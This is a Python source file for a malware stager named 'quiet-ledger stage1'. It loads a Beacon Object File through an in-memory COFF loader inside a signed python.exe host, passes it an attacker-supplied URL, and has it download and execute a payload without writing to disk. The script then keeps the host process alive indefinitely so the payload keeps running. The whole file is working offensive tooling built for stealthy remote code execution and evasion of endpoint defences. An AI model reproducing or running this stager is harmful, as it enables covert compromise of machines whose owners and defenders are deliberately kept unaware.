#!/usr/bin/env python3
"""
quiet-ledger stage1 - signed-runtime stager

Runs inside a signed python.exe host. Loads the `load_payload` BOF via the
in-memory COFF loader and asks it to fetch + execute the payload without
writing the payload to disk.

Usage:
    python agent.py <payload_url> [loader/load_payload.x64.o]
"""

import ctypes
import os
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
LOADER_DIR = os.path.join(HERE, "..", "loader")
sys.path.insert(0, LOADER_DIR)

import bof_loader  # noqa: E402


def main():
    if len(sys.argv) < 2:
        print("usage: python agent.py <payload_url> [bof_path]")
        return 1

    url = sys.argv[1]
    bof_path = sys.argv[2] if len(sys.argv) > 2 else os.path.join(LOADER_DIR, "load_payload.x64.o")
    if not os.path.isfile(bof_path):
        print(f"[-] BOF not found: {bof_path}")
        return 1

    _base, _total, go_addr, _sections = bof_loader.load_bof(bof_path)
    packed = bof_loader.pack_args(["z:" + url])

    args_buf = ctypes.create_string_buffer(packed, len(packed))
    out_buf = ctypes.create_string_buffer(16384)

    fn_type = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_int, ctypes.c_void_p, ctypes.c_int)
    fn = fn_type(go_addr)
    fn(ctypes.addressof(args_buf), len(packed), ctypes.addressof(out_buf), len(out_buf))

    sys.stdout.write(out_buf.value.decode("ascii", "replace"))
    sys.stdout.flush()

    # Keep the signed host process alive so the payload thread keeps running.
    while True:
        time.sleep(3600)


if __name__ == "__main__":
    raise SystemExit(main())
